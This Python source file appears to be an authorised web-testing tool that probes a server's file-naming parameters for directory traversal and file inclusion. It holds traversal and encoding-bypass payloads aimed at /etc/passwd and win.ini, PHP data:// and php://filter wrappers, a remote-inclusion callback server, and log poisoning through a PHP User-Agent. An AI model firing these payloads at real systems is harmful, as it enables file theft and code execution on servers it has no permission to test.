"""Directory-traversal and file-inclusion probe of one web server (WSTG-ATHZ-01 step 2).

`wstg-trav --base URL [--list DIR] [--katana DIR] [--har DIR] [--max N] [--pause S]`

Candidates (a file-naming parameter such as file, path, page, template, include, doc,
download, dir, img, url, or a name containing xml/preview/template/filename like the
vendor parameter `xmlPreview`) come from the tester's list, the crawl, and the HAR: every
GET query parameter, and (with --agree, since re-sending them can change state) from the
HAR every file-naming parameter of a non-GET request too, in its body (e.g. a POST
`xmlPreview` form field) or its query. For each candidate
the tool sends the original value (baseline) and a small fixed set of traversal /
inclusion payloads, keeping the other parameters unchanged, and reports status, size, and
a short body excerpt for each. It flags a TRAVERSAL when a well-known file signature
appears in the response (/etc/passwd, win.ini, web.config, base64 source), PATH DISCLOSURE
when the response reveals an absolute filesystem path the baseline did not (e.g. a full
Windows path printed by an XML/XSLT processor), and a SUSPECTED file-existence oracle / DoS
when a payload makes the server return a 5xx or hang while the baseline answered.

For remote file inclusion the tool runs a short-lived local HTTP server (the callback)
and sends each parameter a URL pointing at it; if the target fetches that URL the
parameter includes a remote file (or is an SSRF), and if the response shows the computed
value the remote file ran. The callback address is auto-detected from the route to the
target, or given with --callback; --no-callback skips it.

For a parameter that is shown to read a local file, the tool also tries log/session
poisoning: it leaves a benign PHP marker in the access log (a poisoned User-Agent/Referer)
and then includes common log and PHP-session paths through the parameter, flagging code
execution when the marker runs. --no-log-poison skips it (it writes to the target's logs).

Safety: only the host of `--base` is contacted directly; redirects are not followed;
without --agree the tool sends GET only (read-only reconnaissance); with --agree a non-GET
candidate is resent with its own method and its captured body, repeating a request the
browsing already made; when the HAR holds a logged-in storage state its cookies are used
so parameters behind login are reached; TLS is not verified; WSTG_PAUSE (--pause) applies.
The callback
server serves only a benign marker from the tester's own host and is closed at the end.
Exit 4 when no request got an answer.
"""
from __future__ import annotations

import argparse
import base64
import http.server
import json
import re
import socket
import sys
import threading
import time
from dataclasses import dataclass, field
from pathlib import Path
from urllib.parse import quote, urlencode, urlsplit

from . import entrypoints as ep
from . import forge as forgemod
from . import har as harmod

# A parameter whose name matches is treated as a file reference. The anchored set is the
# common names; the second alternative matches any name CONTAINING a strong file token
# (xml, preview, template, filename, filepath), so vendor names such as `xmlPreview` are
# caught too.
FILE_PARAM_RE = re.compile(
    r"^(file|path|page|lang|language|template|tpl|include|inc|doc|document|download|dir|folder|"
    r"name|img|image|url|uri|load|read|view|src|pdf|report|style|theme|module|action|cat|content)$"
    r"|xml|preview|template|filename|filepath", re.I)
MAX_PARAMS = 25
EXCERPT_BYTES = 400

# (label, payload) pairs. The payload replaces the parameter's value verbatim (already
# encoded where it needs to be), so the other parameters and the path stay unchanged.
_UP = "../" * 8
PAYLOADS = [
    ("traversal /etc/passwd", _UP + "etc/passwd"),
    ("traversal /etc/hostname", _UP + "etc/hostname"),
    ("backslash ..\\ windows/win.ini", "..\\" * 8 + "windows\\win.ini"),
    ("encoded %2e%2e%2f /etc/passwd", "%2e%2e%2f" * 8 + "etc%2fpasswd"),
    ("double-encoded %252e /etc/passwd", "%252e%252e%252f" * 8 + "etc%252fpasswd"),
    # Overlong UTF-8: %c0%ae = '.', %c0%af = '/'. A decoder that accepts non-shortest forms
    # turns these back into ../ after the path check passed (Tokumaru 6; IIS MS00-057, Nimda).
    ("overlong UTF-8 ../ /etc/passwd", "%c0%ae%c0%ae%c0%af" * 8 + "etc%c0%afpasswd"),
    ("....// bypass /etc/passwd", "....//" * 8 + "etc/passwd"),
    ("absolute /etc/passwd", "/etc/passwd"),
    ("null byte /etc/passwd%00.png", _UP + "etc/passwd%00.png"),
    ("trailing dot /etc/passwd....", _UP + "etc/passwd...."),
    ("php filter wrapper (source disclosure)", "php://filter/convert.base64-encode/resource=index"),
]

# Inclusion-execution markers: a benign payload that, if the parameter includes AND runs
# the content, evaluates an arithmetic expression. Seeing the computed EXEC_RESULT proves
# code execution; seeing EXEC_SOURCE (the un-evaluated expression) means the file was
# included but only displayed. No OS command is run and no external host is contacted.
EXEC_SOURCE = "31337*31337"
EXEC_RESULT = "982007569"                      # 31337 * 31337
_PHP = base64.b64encode(f"<?php echo {EXEC_SOURCE}; ?>".encode()).decode()
EXEC_PAYLOADS = [
    ("php data:// wrapper (code execution)", f"data://text/plain;base64,{_PHP}"),
    ("php data:// wrapper, url-encoded", "data://text/plain;base64," + _PHP.replace("=", "%3d")),
]

# Log / session poisoning: a request whose logged value (User-Agent, Referer) is a benign
# PHP marker leaves that marker in the server's access log; if a parameter then INCLUDES the
# log file and the marker runs, EXEC_RESULT comes back. Tried only on a parameter that already
# showed it reads a local file. The marker writes into the target's logs (a side effect).
POISON = f"<?php echo {EXEC_SOURCE}; ?>"
LOG_PATHS = [
    "var/log/apache2/access.log", "var/log/apache2/error.log",
    "var/log/apache2/other_vhosts_access.log",
    "var/log/nginx/access.log", "var/log/nginx/error.log",
    "var/log/httpd/access_log", "var/log/httpd/error_log",
]
SESSION_PATHS = ["var/lib/php/sessions/sess_{sid}", "tmp/sess_{sid}", "var/lib/php5/sess_{sid}"]


def poison_payloads(cookie: str) -> list[tuple[str, str]]:
    """(label, value) pairs that include a server log or PHP session file through the
    parameter. Each path is tried from the web root (../ prefix) and as an absolute path."""
    paths = list(LOG_PATHS)
    m = re.search(r"(?:^|;\s*)PHPSESSID=([A-Za-z0-9,\-]+)", cookie or "")
    if m:
        paths += [p.format(sid=m.group(1)) for p in SESSION_PATHS]
    out = []
    for p in paths:
        out.append((f"include {p}", _UP + p))
        out.append((f"include /{p}", "/" + p))
    return out


# Remote file inclusion: the tool runs a short-lived HTTP server (the "callback") that
# the target can fetch a benign PHP marker from. If the target fetches it, the parameter
# includes a remote file (or is an SSRF); if the response then shows EXEC_RESULT the
# remote file ran. Only the tester's own host serves the file; nothing external is used.
class Callback:
    def __init__(self, host: str, port: int = 0):
        self.hits: dict[str, str] = {}             # token -> client address that fetched it
        self._lock = threading.Lock()
        self.httpd = http.server.ThreadingHTTPServer(("0.0.0.0", port), self._handler())
        self.port = self.httpd.server_address[1]
        self.base = f"http://{host}:{self.port}"
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()

    def url(self, token: str) -> str:
        return f"{self.base}/p{token}.txt"

    def _handler(self):
        cb = self
        body = f"<?php echo {EXEC_SOURCE}; ?>".encode()

        class H(http.server.BaseHTTPRequestHandler):
            def do_GET(self):                       # noqa: N802
                token = self.path[2:].split(".", 1)[0].split("?", 1)[0]
                with cb._lock:
                    cb.hits.setdefault(token, self.client_address[0])
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            do_POST = do_GET                        # noqa: N815
            do_HEAD = do_GET                        # noqa: N815

            def log_message(self, *a):              # keep the probe output clean
                pass
        return H

    def hit(self, token: str, wait: float = 0.0) -> str | None:
        end = time.monotonic() + wait
        while True:
            with self._lock:
                if token in self.hits:
                    return self.hits[token]
            if time.monotonic() >= end:
                return None
            time.sleep(0.05)

    def close(self):
        self.httpd.shutdown()
        self.httpd.server_close()


def detect_ip(host: str, port: int) -> str | None:
    """The local address the OS would use to reach the target (so the target can reach
    it back). None when there is no route (for example the target is only reachable
    through a proxy); then a callback address must be given explicitly."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect((host, port))
            return s.getsockname()[0]
        finally:
            s.close()
    except OSError:
        return None


def start_callback(args, pr) -> tuple[Callback | None, str]:
    """Start the callback server, or return (None, reason) when it is off or impossible."""
    if args.no_callback:
        return None, "remote file inclusion test off (--no-callback)"
    if args.callback:
        u = urlsplit(args.callback if "://" in args.callback else "http://" + args.callback)
        host, port = u.hostname, (u.port or 0)
        if not host:
            return None, f"bad --callback {args.callback!r}"
    else:
        host, port = detect_ip(pr.host, pr.port), 0
        if not host:
            return None, (f"no callback address found (no route to {pr.host}); pass "
                          "--callback http://YOUR-IP:PORT to test remote file inclusion")
    try:
        return Callback(host, port), ""
    except OSError as e:
        return None, f"could not start the callback server: {e}"


# A response matching one of these almost certainly contains an out-of-scope file.
SIGNATURES = [
    ("/etc/passwd", re.compile(r"root:.*?:0:0:", re.S)),
    ("win.ini", re.compile(r"(?i)\[(fonts|extensions|mci extensions)\]|for 16-bit app support")),
    # web.config / IIS application config: strong, config-only element names.
    ("web.config", re.compile(r"(?i)<(connectionStrings|system\.webServer|machineKey|appSettings)\b")),
    ("base64-encoded source", re.compile(r"PD9waHA|PD9QSFA|PCFET0NUWVBF")),   # "<?php"/"<!DOCTYPE" base64
]

# Absolute filesystem paths disclosed in a response (e.g. the full resolved Windows path
# an XSLT/XML processor prints in a "not found" error). A Windows path matches any drive
# and directory chain, so a vendor path like D:\Applications\WIMS\XmlFiles\... is caught.
WIN_PATH_RE = re.compile(r"[A-Za-z]:\\[\w.$()-]+(?:\\[\w.$()-]+)+")
UNIX_PATH_RE = re.compile(r"(?:/(?:var|usr|home|srv|opt|etc|tmp|www|app|Applications)/)[\w./-]+")


def disclosed_paths(body: str) -> set:
    """Absolute filesystem paths quoted in the body (bounded), to catch path disclosure."""
    found: set = set()
    for rx in (WIN_PATH_RE, UNIX_PATH_RE):
        for m in rx.finditer(body or ""):
            found.add(m.group(0))
            if len(found) >= 20:
                return found
    return found


def _is_error_or_hang(a: "ep.Answer") -> bool:
    """A server-side 5xx, or a request that timed out / the connection was dropped - the
    states a file-existence oracle or a thread-exhaustion DoS shows."""
    if a.status is not None:
        return a.status >= 500
    e = (a.error or "").lower()
    return "timed out" in e or "timeout" in e or "reset" in e or "broken" in e


@dataclass
class Candidate:
    path: str
    param: str
    pairs: list[tuple[str, str]] = field(default_factory=list)   # GET: the full query, raw (name, value)
    index: int = -1                     # GET: which pair is the file parameter
    sources: set = field(default_factory=set)
    req: "forgemod.Req | None" = None   # non-GET candidates carry the captured request
    in_body: bool = False               # the file parameter is in the body (else the query)

    def url(self, base: str, payload: str) -> str:
        q = "&".join(f"{n}={payload if i == self.index else v}" for i, (n, v) in enumerate(self.pairs))
        return f"{base}{self.path}?{q}"

    @property
    def method(self) -> str:
        return self.req.method if self.req is not None else "GET"

    @property
    def baseline_value(self) -> str:
        if self.req is None:
            return self.pairs[self.index][1]
        src = self.req.body_params if self.in_body else self.req.query
        return next((v for n, v in src if n == self.param), "")

    @property
    def header(self) -> str:
        if self.req is None:
            return f"{self.path}?{self.param}="
        return f"{self.method} {self.path} [{'body' if self.in_body else 'query'} {self.param}=]"

    def send(self, base: str, payload: str, cookie: str) -> "ep.Answer":
        """Resend the request with the file parameter set to `payload` verbatim (so the
        payload's own encoding is preserved, like the GET path), every other parameter
        kept. GET builds the query URL; a non-GET candidate rebuilds its body (or query)."""
        if self.req is None:
            return ep.fetch(self.url(base, payload), cookie)
        return _send_req(self.req, self.param, self.in_body, payload, cookie or self.req.cookie)


def _send_req(req: "forgemod.Req", name: str, in_body: bool, payload: str, cookie: str) -> "ep.Answer":
    """Rebuild and send a captured non-GET request with parameter `name` set to `payload`
    verbatim (payload encoding preserved), every other parameter kept with its real value."""
    sp = urlsplit(req.url)
    url = f"{sp.scheme}://{sp.netloc}{sp.path}"
    extra: dict = {}
    data: bytes | None = None
    query_raw = "&".join(f"{n}=" + (payload if (not in_body and n == name) else quote(v, safe=""))
                         for n, v in req.query)
    if query_raw:
        url += "?" + query_raw
    if in_body and req.is_json:
        body = [(n, payload if n == name else v) for n, v in req.body_params]
        data = json.dumps(dict(body)).encode()
        extra["Content-Type"] = "application/json"
    elif in_body:
        data = "&".join(f"{n}=" + (payload if n == name else quote(v, safe=""))
                        for n, v in req.body_params).encode()
        extra["Content-Type"] = "application/x-www-form-urlencoded"
    elif req.is_json and req.body_params:
        data = json.dumps(dict(req.body_params)).encode()
        extra["Content-Type"] = "application/json"
    elif req.body_params:
        data = urlencode(req.body_params, quote_via=quote).encode()
        extra["Content-Type"] = "application/x-www-form-urlencoded"
    elif req.body_text:
        data = req.body_text.encode()
        if req.content_type:
            extra["Content-Type"] = req.content_type
    return ep.fetch(url, cookie=cookie, extra_headers=extra or None, data=data, method=req.method)


class Probe:
    def __init__(self, base: str):
        u = urlsplit(base)
        self.scheme, self.host = u.scheme, (u.hostname or "").lower()
        self.port = u.port or (443 if u.scheme == "https" else 80)
        self.base = f"{u.scheme}://{u.netloc}"
        self.cands: dict[tuple[str, str], Candidate] = {}
        self.notes: list[str] = []

    def _on_host(self, url: str) -> str | None:
        u = urlsplit(url.strip())
        if not u.scheme:
            return None
        try:
            port = u.port or (443 if u.scheme == "https" else 80)
        except ValueError:
            return None
        if (u.hostname or "").lower() != self.host or port != self.port:
            return None
        return u.path or "/"

    def add_url(self, url: str, source: str) -> None:
        path = self._on_host(url)
        if path is None:
            return
        _, _, query = url.partition("?")
        if not query:
            return
        pairs = [(kv.split("=", 1)[0], kv.split("=", 1)[1] if "=" in kv else "") for kv in query.split("&") if kv]
        for i, (name, _) in enumerate(pairs):
            if FILE_PARAM_RE.search(name):
                self.cands.setdefault((path, name), Candidate(path, name, pairs, i)).sources.add(source)


def _read(path: Path) -> str:
    return path.read_text(errors="replace")


def collect_candidates(pr: Probe, args) -> list[tuple[str, dict]]:
    """Fill pr.cands from the list, crawl, and HAR; return the HAR storage states."""
    for f in ep._files(Path(args.list) if args.list else None):
        for line in _read(f).splitlines():
            line = line.strip()
            if line and not line.startswith("#"):
                url = line if "://" in line else self_join(pr.base, line)
                if pr._on_host(url) is None:
                    pr.notes.append(f"list: {line} is not a URL on {pr.host} with a query; skipped")
                else:
                    pr.add_url(url, "list")
    kat = Path(args.katana) / "katana.txt" if args.katana else None
    if kat and kat.is_file():
        for line in _read(kat).splitlines():
            if "://" in line:
                pr.add_url(line.split()[0], "crawl")
    states = []
    if args.har:
        inv = ep.Inventory(pr.base + "/")
        states = ep.read_har(inv, Path(args.har))
        for e in inv.entries.values():
            if e.params.get("query"):
                pr.add_url(pr.base + e.path + "?" + "&".join(f"{n}=x" for n in sorted(e.params["query"])), "har")
    return states


def collect_post_candidates(pr: Probe, args) -> list[Candidate]:
    """Non-GET requests from the HAR whose body or query carries a file-naming parameter.
    GET requests are already covered by collect_candidates; this adds POST/PUT/PATCH so a
    file reference sent in a request body (e.g. an `xmlPreview` form field) is probed too."""
    out: list[Candidate] = []
    seen: set = set()
    if not args.har or not getattr(args, "agree", False):
        return out                 # re-sending a non-GET request can change state: needs --agree
    for r in forgemod.gather_requests(pr.base, Path(args.har)):
        if r.method == "GET":
            continue
        up = urlsplit(r.url)
        if (up.hostname or "").lower() != pr.host:
            continue
        path = up.path or "/"
        for in_body, src in ((True, r.body_params), (False, r.query)):
            for name, _ in src:
                if not FILE_PARAM_RE.search(name):
                    continue
                key = (r.method, path, in_body, name)
                if key in seen:
                    continue
                seen.add(key)
                out.append(Candidate(path, name, req=r, in_body=in_body, sources={"har"}))
    return out


def self_join(base: str, line: str) -> str:
    return base + "/" + line.lstrip("/")


def signature(body: str) -> str | None:
    for name, rx in SIGNATURES:
        if rx.search(body):
            return name
    return None


def _excerpt(body: str) -> str:
    return re.sub(r"\s+", " ", body[:EXCERPT_BYTES]).strip()


def run(args) -> int:
    pr = Probe(args.base)
    states = collect_candidates(pr, args)
    cookie = ""
    role = ""
    for r, st in states:
        if not harmod._ANON_ROLE_RE.match(r):
            ck = ep.cookie_header(st, pr.scheme, pr.host, "/")
            if ck:
                cookie, role = ck, r
                break
    cands = list(pr.cands.values()) + collect_post_candidates(pr, args)
    listed = [c for c in cands if "list" in c.sources]
    rest = [c for c in cands if "list" not in c.sources]
    probe = listed + rest[: max(0, args.max - len(listed))]
    over = cands[len(probe):] if len(cands) > len(probe) else []

    cb, cb_note = start_callback(args, pr)
    print(f"# traversal/inclusion probe of {pr.base}; redirects not followed, only {pr.host} contacted")
    print(f"# cookies: {'logged-in session ' + role if cookie else 'none (anonymous)'}")
    print(f"# {len(cands)} file-naming parameter(s); {len(probe)} probed, {len(over)} over the limit of {args.max}")
    if getattr(args, "agree", False):
        print("# --agree: non-GET requests from the HAR are re-sent with their own method and body too")
    elif args.har:
        print("# GET only (pass --agree to also probe file parameters in non-GET request bodies, which re-sends them)")
    if cb:
        print(f"# remote file inclusion: the target is asked to fetch a benign file from the callback at {cb.base}")
    else:
        print(f"# {cb_note}")
    for n in pr.notes:
        print(f"# {n}")

    sent = answered = 0
    seeded = False
    try:
        for idx, c in enumerate(probe):
            print()
            print(f"== {c.header}   [sources: {', '.join(sorted(c.sources))}]")
            includable = False
            base_ans = c.send(pr.base, c.baseline_value, cookie)
            sent += 1
            answered += base_ans.status is not None
            base_paths = disclosed_paths(base_ans.body)
            base_err = _is_error_or_hang(base_ans)
            print(f"   baseline ({c.param}={c.baseline_value or '(empty)'}): {base_ans.short()}")
            for label, payload in PAYLOADS:
                if args.pause:
                    time.sleep(args.pause)
                a = c.send(pr.base, payload, cookie)
                sent += 1
                answered += a.status is not None
                hit = signature(a.body) if a.status == 200 else None
                includable = includable or bool(hit)
                new_paths = disclosed_paths(a.body) - base_paths
                oracle = _is_error_or_hang(a) and not base_err
                flags = []
                if hit:
                    flags.append(f"TRAVERSAL: response contains {hit}")
                elif a.status == 200 and base_ans.status == 200 and abs(a.size - base_ans.size) > max(64, base_ans.size // 2):
                    flags.append("changed a lot from the baseline (check the excerpt)")
                if new_paths:
                    flags.append("PATH DISCLOSURE: the response reveals a filesystem path - "
                                 + ", ".join(sorted(new_paths))[:200])
                if oracle:
                    flags.append("SUSPECTED file-existence oracle / DoS: this payload made the server "
                                 "5xx or hang while the baseline answered (a 5xx/timeout that tracks the "
                                 "referenced file is a binary existence oracle; sustained, it can exhaust "
                                 "worker threads)")
                flag = "".join(f"   <= {f}" for f in flags)
                print(f"   {label}: {a.short()}{flag}")
                if flags:
                    print(f"       excerpt: {_excerpt(a.body)}")
            for label, payload in EXEC_PAYLOADS:
                if args.pause:
                    time.sleep(args.pause)
                a = c.send(pr.base, payload, cookie)
                sent += 1
                answered += a.status is not None
                flag = ""
                if a.status == 200 and EXEC_RESULT in a.body:
                    flag = "   <= CODE EXECUTION: the included wrapper ran (evaluated an expression)"
                elif a.status == 200 and EXEC_SOURCE in a.body:
                    flag = "   <= included but shown as source, not executed"
                includable = includable or bool(flag)
                print(f"   {label}: {a.short()}{flag}")
                if flag:
                    print(f"       excerpt: {_excerpt(a.body)}")
            if cb:
                if args.pause:
                    time.sleep(args.pause)
                url = cb.url(str(idx))
                a = c.send(pr.base, url, cookie)
                sent += 1
                answered += a.status is not None
                client = cb.hit(str(idx), wait=2.0)
                shown = a.status == 200 and EXEC_RESULT in a.body
                src = a.status == 200 and EXEC_SOURCE in a.body
                includable = includable or bool(client) or shown or src
                if client and shown:
                    flag = f"   <= REMOTE CODE EXECUTION: the target fetched your file (from {client}) and ran it"
                elif client and src:
                    flag = f"   <= REMOTE FILE INCLUDED as source: fetched from {client}, not executed"
                elif client:
                    flag = f"   <= SSRF/RFI: the target fetched the callback (from {client}); output not reflected"
                elif shown:
                    flag = "   <= CODE EXECUTION but no callback hit (check the excerpt)"
                else:
                    flag = "   <= no callback received (remote include likely disabled, or the callback is unreachable)"
                print(f"   remote file inclusion ({url}): {a.short()}{flag}")
                if client or shown or src:
                    print(f"       excerpt: {_excerpt(a.body)}")
            if includable and not args.no_log_poison:
                if not seeded:
                    for _ in range(2):          # leave the PHP marker in the access log
                        ep.fetch(pr.base + "/", cookie, extra_headers={"User-Agent": POISON, "Referer": POISON})
                        if args.pause:
                            time.sleep(args.pause)
                    seeded = True
                payloads = poison_payloads(cookie)
                hits = []
                for label, payload in payloads:
                    if args.pause:
                        time.sleep(args.pause)
                    a = c.send(pr.base, payload, cookie)
                    sent += 1
                    answered += a.status is not None
                    if a.status == 200 and EXEC_RESULT in a.body:
                        hits.append(f"   {label}: {a.short()}   <= LOG/SESSION POISONING: the included log ran your marker (code execution)")
                        hits.append(f"       excerpt: {_excerpt(a.body)}")
                    elif a.status == 200 and EXEC_SOURCE in a.body:
                        hits.append(f"   {label}: {a.short()}   <= the log/session file was included (your marker is in it) but not executed")
                        hits.append(f"       excerpt: {_excerpt(a.body)}")
                print(f"   log/session poisoning: seeded the log with a PHP marker, tried {len(payloads)} log/session path(s)"
                      + ("" if hits else "; none included"))
                for ln in hits:
                    print(ln)
    finally:
        if cb:
            cb.close()
    if over:
        print()
        print(f"== not probed (over the limit of {args.max}; add them to the list to probe them)")
        for c in over:
            print(f"   {c.header}")
    if not probe:
        print("\n(no file-naming parameter found: type candidate URLs in the list, or collect the crawl/HAR)")
        return 0
    if sent and not answered:
        print(f"no request to {pr.base} got an answer; collect again", file=sys.stderr)
        return 4
    return 0


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="wstg-trav", description=__doc__.split("\n\n")[0])
    ap.add_argument("--base", required=True, help="base URL of the target (the only host contacted)")
    for opt in ("list", "katana", "har"):
        ap.add_argument(f"--{opt}", help="evidence version folder (optional)")
    ap.add_argument("--max", type=int, default=MAX_PARAMS, help="file-naming parameters to probe")
    ap.add_argument("--pause", type=int, default=0)
    ap.add_argument("--callback", help="base URL the target should fetch the remote-inclusion file from "
                    "(http://IP[:PORT]); auto-detected from the route to the target when omitted")
    ap.add_argument("--no-callback", action="store_true", help="skip the remote file inclusion test")
    ap.add_argument("--no-log-poison", action="store_true",
                    help="skip log/session poisoning (it leaves a PHP marker in the target's logs)")
    ap.add_argument("--agree", action="store_true",
                    help="also probe file parameters in non-GET request bodies from the HAR; this "
                         "re-sends those requests (POST/PUT/PATCH/DELETE), which can change state")
    return run(ap.parse_args(argv))


if __name__ == "__main__":
    raise SystemExit(main())
